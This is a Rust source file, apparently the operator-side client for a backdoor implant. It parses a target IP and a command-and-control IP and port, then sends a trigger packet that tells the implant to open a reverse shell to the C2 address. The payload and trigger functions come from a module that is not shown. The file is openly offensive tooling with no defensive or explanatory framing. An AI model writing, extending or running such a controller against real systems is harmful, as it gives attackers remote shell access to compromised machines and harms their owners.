#[path = "../../src/config.rs"]
mod config;
mod trigger;

use std::net::Ipv4Addr;
use std::process::exit;
use std::str::FromStr;

use trigger::{revshell_payload, send_trigger, ActionKind};

fn usage(prog: &str) {
    eprintln!("usage: {prog} <dst_ip> revshell <c2_ip> <port>");
}

fn run() -> Result<(), String> {
    let args: Vec<String> = std::env::args().collect();
    if args.len() < 3 {
        usage(&args[0]);
        return Err("missing arguments".into());
    }

    let dst = Ipv4Addr::from_str(&args[1]).map_err(|_| "bad destination ip")?;
    if args[2] != "revshell" {
        return Err(format!("unknown action: {}", args[2]));
    }

    let ip_arg = args.get(3).ok_or("revshell requires c2 ip")?;
    let port_arg = args.get(4).ok_or("revshell requires port")?;
    let ip = Ipv4Addr::from_str(ip_arg).map_err(|_| format!("bad ip: {ip_arg}"))?;
    let port: u16 = port_arg.parse().map_err(|_| format!("bad port: {port_arg}"))?;
    send_trigger(dst, ActionKind::RevShell, &revshell_payload(ip, port))
        .map_err(|e| format!("send failed: {e}"))
}

fn main() {
    if let Err(e) = run() {
        eprintln!("error: {e}");
        exit(1);
    }
}
